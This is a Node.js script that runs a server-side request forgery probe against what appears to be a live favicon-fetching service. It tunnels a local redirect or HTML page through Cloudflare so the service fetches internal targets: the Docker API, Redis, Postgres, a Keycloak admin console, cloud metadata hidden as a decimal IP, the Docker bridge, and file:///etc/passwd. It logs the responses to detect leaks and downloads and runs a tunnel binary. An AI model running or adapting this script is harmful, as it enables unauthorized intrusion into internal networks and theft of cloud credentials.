const http=require('http'), https=require('https'), {spawn,execSync}=require('child_process'), crypto=require('crypto');
let cfg={mode:'html',target:'http://127.0.0.1/favicon.ico'};
const srv=http.createServer((req,res)=>{
  if(cfg.mode==='redirect'){res.writeHead(302,{Location:cfg.target});res.end();}
  else{const b=`<html><head><link rel="icon" href="${cfg.target}"><link rel="shortcut icon" href="${cfg.target}"></head><body>w4</body></html>`;res.writeHead(200,{'Content-Type':'text/html'});res.end(b);}
});
srv.listen(18080);
const UA='Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/138.0.0.0 Safari/537.36';
function startTunnel(){return new Promise((resolve,reject)=>{
  const p=spawn('/tmp/cloudflared',['tunnel','--url','http://127.0.0.1:18080','--no-autoupdate']);
  let buf=''; const t=setTimeout(()=>{p.kill();reject(new Error('timeout'))},30000);
  const on=d=>{buf+=String(d);const m=buf.match(/https:\/\/([a-z0-9-]+)\.trycloudflare\.com/);if(m){clearTimeout(t);resolve({p,host:m[1]});}};
  p.stdout.on('data',on); p.stderr.on('data',on);
});}
function fetchIcon(host){return new Promise(resolve=>{
  const u=`https://vault.stormtrade.dev/icons/${host}/icon.png`;
  const req=https.get(u,{headers:{'User-Agent':UA}},res=>{const c=[];res.on('data',d=>c.push(d));res.on('end',()=>{const b=Buffer.concat(c);resolve({status:res.statusCode,bytes:b.length,sha:crypto.createHash('sha256').update(b).digest('hex').slice(0,16),magic:b.slice(0,12).toString('hex')});});});
  req.on('error',e=>resolve({error:String(e).slice(0,120)})); req.setTimeout(25000,()=>{req.destroy();resolve({error:'timeout'})});
});}
const wait=ms=>new Promise(r=>setTimeout(r,ms));
const P=[
 ['control_redirect','redirect','https://www.google.com/favicon.ico'],
 ['control_html_loopback','html','http://2130706433/favicon.ico'],
 ['dokploy_3000_favicon','html','http://127.0.0.1:3000/favicon.ico'],
 ['dokploy_3000_auth_ok','html','http://127.0.0.1:3000/api/auth/ok'],
 ['keycloak_8080_favicon','html','http://127.0.0.1:8080/favicon.ico'],
 ['keycloak_8080_admin','html','http://127.0.0.1:8080/auth/admin/master/console/'],
 ['postgres_5432','html','http://127.0.0.1:5432/'],
 ['redis_6379','html','http://127.0.0.1:6379/'],
 ['docker_2375_version','html','http://127.0.0.1:2375/version'],
 ['metadata','html','http://2852039166/latest/meta-data/'],
 ['file_scheme','html','file:///etc/passwd'],
 ['docker_bridge_172_17_0_1','html','http://172.17.0.1/favicon.ico'],
];
(async()=>{
 try{execSync('curl -sL -o /tmp/cloudflared https://github.com/cloudflare/cloudflared/releases/latest/download/cloudflared-linux-amd64 && chmod +x /tmp/cloudflared',{stdio:'ignore'});}catch(e){}
 for(const [name,mode,target] of P){
  cfg={mode,target}; await wait(300);
  let t; try{t=await startTunnel();}catch(e){console.log('PROBE',name,'TUNNEL_FAIL',String(e));continue;}
  await wait(2000);
  const r=await fetchIcon(t.host); t.p.kill();
  console.log('PROBE',name,JSON.stringify(Object.assign({mode,target,host:t.host},r)));
  await wait(3000);
 }
 try{srv.close();}catch(e){}
 console.log('DONE');
})();
